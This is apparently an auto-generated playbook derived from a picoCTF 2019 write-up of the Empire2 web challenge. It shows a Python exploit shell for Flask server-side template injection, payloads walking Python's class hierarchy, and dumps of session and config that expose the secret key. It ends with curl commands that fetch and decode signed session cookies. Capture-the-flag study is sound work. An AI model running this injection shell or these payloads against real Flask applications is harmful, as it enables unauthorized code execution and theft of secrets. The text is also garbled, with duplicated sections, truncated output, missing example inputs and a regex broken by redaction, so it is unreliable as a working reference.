# Empire2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0D4E0AE1A94F9DDF`
> Repository: Dvd848/CTFs
> Original path: 2019_picoCTF/Empire2.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_picoCTF/Empire2.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** picoCTF
**Difficulty:** 

## Description

Well done, Agent 513! Our sources say Evil Empire Co is passing secrets around when you log in: https://2019shell1.picoctf.com/problem/13253/, can you help us find it?

## Concept

Well done, Agent 513! Our sources say Evil Empire Co is passing secrets around when you log in: https://2019shell1.picoctf.com/problem/13253/, can you help us find it?

## Objective

Reproduce the documented solution for Empire2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:
- Session
- Flask Cookie
- Flask Cookie (command 2)

## Tools

curl, python

## Phases

### exploitation: Solution:

This is the follow-up for Empire1. The website interface is the same, but the SQL injection vulnerability that worked last time is blocked now. Instead, we have a Flask template injection vulnerability: (Some) Python code entered between double curly brackets is executed, and the output contains the response instead of the raw expression. For example, we can enter: And as a response, see: We'll use a slightly modified version of Empire1's shell utility to explore this challenge: Since direct acc

```python
import re
import html
import requests
from cmd import Cmd
from bs4 import BeautifulSoup

class Empire2(object):
    BASE_URL = "https://2019shell1.picoctf.com/problem/13253"
    
    def __init__(self):
        self.session = requests.Session() 
        
    def login(self, username, password):
        text = self.post(self.BASE_URL + "/login", {"username": username, "password": password})
        if "Invalid username or password" in text:
            raise Exception("Can't login")

    def post(self, uri, data):
        r = self.session.get(uri, headers = {"Referer": uri})
        csrf = self.get_csrf_token(r.text)
        d = {"csrf_token": csrf}
        d.update(data)
        r = self.session.post(uri, data = d, allow_redirects = True, headers = {"Referer": uri})
        if r.status_code != 200:
            raise Exception("Can't post to '{}'".format(uri))
        return r.text

    def add_item(self, item):
        text = self.post(self.BASE_URL + "/add_item", {"item": item})
        if "Item Added" not in text:
            raise Exception("Can't add item '{}'".format(item))

    def get_last_item(self):
        r = self.session.get(self.BASE_URL + "/list_items")

        # Due to a bug in the website, there is an incorrect "" tag in the middle of the source code.
        # This causes BeautifulSoup to fail, so we just remote it
        html = r.text.replace("", "", 1) 

        parsed_html = BeautifulSoup(html, "lxml")
        return parsed_html.body.find_all('div', attrs={'class':'well well-sm'})[-1].findChildren("li" , recursive=False)[0].get_text().replace("Very Urgent: ", "")

    def get_csrf_token(self, html):
        token = <REDACTED_SECRET>'', html, re.MULTILINE)
        if token is None:
            raise Exception("Can't find CSRF token")
        return token.group(1)

class MyPrompt(Cmd):
    def __init__(self):
        Cmd.__init__(self)
        self.site = Empire2()
        self.site.login("user", "password")
        print "Logged in"

    def do_exit(self, inp):
        return True
 
    def do_send(self, param):
        # Literal curly brackets are escaped by another set of curly brackets
        q = "{{{{{}}}}}".format(param) 
        print "Sending: '{}'".format(q)
        self.site.add_item(q)
        print self.site.get_last_item()
 
MyPrompt().cmdloop()
```

**Expected:** {{4*4}}
...
Very Urgent: 16
...
root@kali:/media/sf_CTFs/pico/Empire2# python shell.py
Logged in
(Cmd) send 4*4
Sending: '{{4*4}}'

16

(Cmd) send ''.__class__
Sending: '{{''.__class__}}'

(Cmd) send ''.__class__.mro()
Sending: '{{''.__class__.mro()}}'

[, ]

(Cmd) send ''.__class__.mro()[1]
Sending: '{{''.__class__.mro()[1]}}'

(Cmd) send ''.__class__.mro()[1].__subclasses__()
Sending: '{{''.__class__.mro()[1].__subclasses__()}}'

[, , , , , , , , , , , , , , , , , , , , , , , , , , <class 'managedbuf

### analysis: Session

The flag is in the user session (source):

```bash
root@kali:/media/sf_CTFs/pico/Empire2# python shell.py
Logged in
(Cmd) send session
Sending: '{{session}}'

(Cmd)
```

### analysis: Flask Cookie

We can decode the cookie with the secret key (source). This is probably the intended solution. We dump the config: The secret key is: Now we fetch the cookie: And try to decode it with flask-session-cookie-manager: No flag yet. We try to add an item and then decode the new cookie: No cookie yet. Maybe we need to list the items? We can finally see the flag using this method. Template injection was much easier :-)

```bash
root@kali:/media/sf_CTFs/pico/Empire2# python shell.py
Logged in
(Cmd) send config
Sending: '{{config}}'
```

**Expected:** root@kali:/media/sf_CTFs/pico/Empire2# c=.eJwljzlqA0EUBe_SsYJe_qrLiP4bNgYbZqTI-O4acPDCour9tkcdeX60-_N45a09PqPdm0KV7kWJyMEbnDNCycmhVKX3jh25g1lZmuCetFXZcuiMwQTTRPrwpZGFq88xEFYIb9YSJQAunZgbFJzQISZOBzaiUWC73ZqfRz2eP1_5ffUE4tIuEuHbS6gqaNlMvHYJc4uz4aCLe515_J9Y7e8NdkY-9w.XaWvvA.J1ZL5OMpkoGhBUIwKwNMh0Qxj_w
root@kali:/media/sf_CTFs/pico/Empire2# python ~/utils/flask-session-cookie-manager/flask_session_cookie_manager2.py decode -s '<REDACTED_FLAG>' -c "$c"
{u'csrf_token': u'd5539088ddcacf86ffd63b2e5b2e2d1ea8c7b516', u'_fresh': True, u'user_id': u'3', u'_id': u'94ff9a36e557d7a4c7edd96c6c4f998000505704bbfbeb85a26a997be192d17642b8801c39def530211543d87a79f896447f925ea494c65c4d252c47b661f4ba'}
...
root@kali:/media/sf_CTFs/pico/Empire2# curl "https://2019shell1.picoctf.com/problem/13253/add_item" --cookie "cookies.txt" --cookie-jar "cookies.txt" -s -v --data "csrf_token=$(curl "https://2019shell1.picoctf.com/problem/13253/add_item" --cookie "cookies.txt" --cookie-jar "cookies.txt" -s | grep csrf | awk '{ printf $5 }' | sed 's/value="//g' | sed 's/">//')&item=test" 2>&1 | grep Cookie
> Cookie: session=.eJwljzlqA0EUBe_SsYJe_qrLiP4bNgYbZqTI-O4acPDCour9tkcdeX60-_N45a09

### analysis: Flask Cookie (command 2)

We can decode the cookie with the secret key (source). This is probably the intended solution. We dump the config: The secret key is: Now we fetch the cookie: And try to decode it with flask-session-cookie-manager: No flag yet. We try to add an item and then decode the new cookie: No cookie yet. Maybe we need to list the items? We can finally see the flag using this method. Template injection was much easier :-)

Documented artifact:
'SECRET_KEY': '<REDACTED_FLAG>'

**Expected:** root@kali:/media/sf_CTFs/pico/Empire2# c=.eJwljzlqA0EUBe_SsYJe_qrLiP4bNgYbZqTI-O4acPDCour9tkcdeX60-_N45a09PqPdm0KV7kWJyMEbnDNCycmhVKX3jh25g1lZmuCetFXZcuiMwQTTRPrwpZGFq88xEFYIb9YSJQAunZgbFJzQISZOBzaiUWC73ZqfRz2eP1_5ffUE4tIuEuHbS6gqaNlMvHYJc4uz4aCLe515_J9Y7e8NdkY-9w.XaWvvA.J1ZL5OMpkoGhBUIwKwNMh0Qxj_w
root@kali:/media/sf_CTFs/pico/Empire2# python ~/utils/flask-session-cookie-manager/flask_session_cookie_manager2.py decode -s '<REDACTED_FLAG>' -c "$c"
{u'csrf_token': u'd5539088ddcacf86ffd63b2e5b2e2d1ea8c7b516', u'_fresh': True, u'user_id': u'3', u'_id': u'94ff9a36e557d7a4c7edd96c6c4f998000505704bbfbeb85a26a997be192d17642b8801c39def530211543d87a79f896447f925ea494c65c4d252c47b661f4ba'}
...
root@kali:/media/sf_CTFs/pico/Empire2# curl "https://2019shell1.picoctf.com/problem/13253/add_item" --cookie "cookies.txt" --cookie-jar "cookies.txt" -s -v --data "csrf_token=$(curl "https://2019shell1.picoctf.com/problem/13253/add_item" --cookie "cookies.txt" --cookie-jar "cookies.txt" -s | grep csrf | awk '{ printf $5 }' | sed 's/value="//g' | sed 's/">//')&item=test" 2>&1 | grep Cookie
> Cookie: session=.eJwljzlqA0EUBe_SsYJe_qrLiP4bNgYbZqTI-O4acPDCour9tkcdeX60-_N45a09

### analysis: Flask Cookie (command 3)

We can decode the cookie with the secret key (source). This is probably the intended solution. We dump the config: The secret key is: Now we fetch the cookie: And try to decode it with flask-session-cookie-manager: No flag yet. We try to add an item and then decode the new cookie: No cookie yet. Maybe we need to list the items? We can finally see the flag using this method. Template injection was much easier :-)

```bash
root@kali:/media/sf_CTFs/pico/Empire2# curl "https://2019shell1.picoctf.com/problem/13253/login" --cookie "cookies.txt" --cookie-jar "cookies.txt" -s -v --data "csrf_token=$(curl "https://2019shell1.picoctf.com/problem/13253/login" --cookie "cookies.txt" --cookie-jar "cookies.txt" -s | grep csrf | awk '{ printf $5 }' | sed 's/value="//g' | sed 's/">//')&username=user&password=<REDACTED_SECRET>" 2>&1 | grep Cookie
Cookie: session=eyJfZnJlc2giOmZhbHNlLCJjc3JmX3Rva2VuIjoiZDU1MzkwODhkZGNhY2Y4NmZmZDYzYjJlNWIyZTJkMWVhOGM3YjUxNiJ9.XaWvuQ.O3jA4KKsTj0ZUrOcDxKxY29EIng
< Vary: Cookie
< Set-Cookie: session=.eJwljzlqA0EUBe_SsYJe_qrLiP4bNgYbZqTI-O4acPDCour9tkcdeX60-_N45a09PqPdm0KV7kWJyMEbnDNCycmhVKX3jh25g1lZmuCetFXZcuiMwQTTRPrwpZGFq88xEFYIb9YSJQAunZgbFJzQISZOBzaiUWC73ZqfRz2eP1_5ffUE4tIuEuHbS6gqaNlMvHYJc4uz4aCLe515_J9Y7e8NdkY-9w.XaWvvA.J1ZL5OMpkoGhBUIwKwNMh0Qxj_w; HttpOnly; Path=/
```

**Expected:** root@kali:/media/sf_CTFs/pico/Empire2# c=.eJwljzlqA0EUBe_SsYJe_qrLiP4bNgYbZqTI-O4acPDCour9tkcdeX60-_N45a09PqPdm0KV7kWJyMEbnDNCycmhVKX3jh25g1lZmuCetFXZcuiMwQTTRPrwpZGFq88xEFYIb9YSJQAunZgbFJzQISZOBzaiUWC73ZqfRz2eP1_5ffUE4tIuEuHbS6gqaNlMvHYJc4uz4aCLe515_J9Y7e8NdkY-9w.XaWvvA.J1ZL5OMpkoGhBUIwKwNMh0Qxj_w
root@kali:/media/sf_CTFs/pico/Empire2# python ~/utils/flask-session-cookie-manager/flask_session_cookie_manager2.py decode -s '<REDACTED_FLAG>' -c "$c"
{u'csrf_token': u'd5539088ddcacf86ffd63b2e5b2e2d1ea8c7b516', u'_fresh': True, u'user_id': u'3', u'_id': u'94ff9a36e557d7a4c7edd96c6c4f998000505704bbfbeb85a26a997be192d17642b8801c39def530211543d87a79f896447f925ea494c65c4d252c47b661f4ba'}
...
root@kali:/media/sf_CTFs/pico/Empire2# curl "https://2019shell1.picoctf.com/problem/13253/add_item" --cookie "cookies.txt" --cookie-jar "cookies.txt" -s -v --data "csrf_token=$(curl "https://2019shell1.picoctf.com/problem/13253/add_item" --cookie "cookies.txt" --cookie-jar "cookies.txt" -s | grep csrf | awk '{ printf $5 }' | sed 's/value="//g' | sed 's/">//')&item=test" 2>&1 | grep Cookie
> Cookie: session=.eJwljzlqA0EUBe_SsYJe_qrLiP4bNgYbZqTI-O4acPDCour9tkcdeX60-_N45a09

## Source

- Repository: `Dvd848/CTFs`
- Path: `2019_picoCTF/Empire2.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_picoCTF/Empire2.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
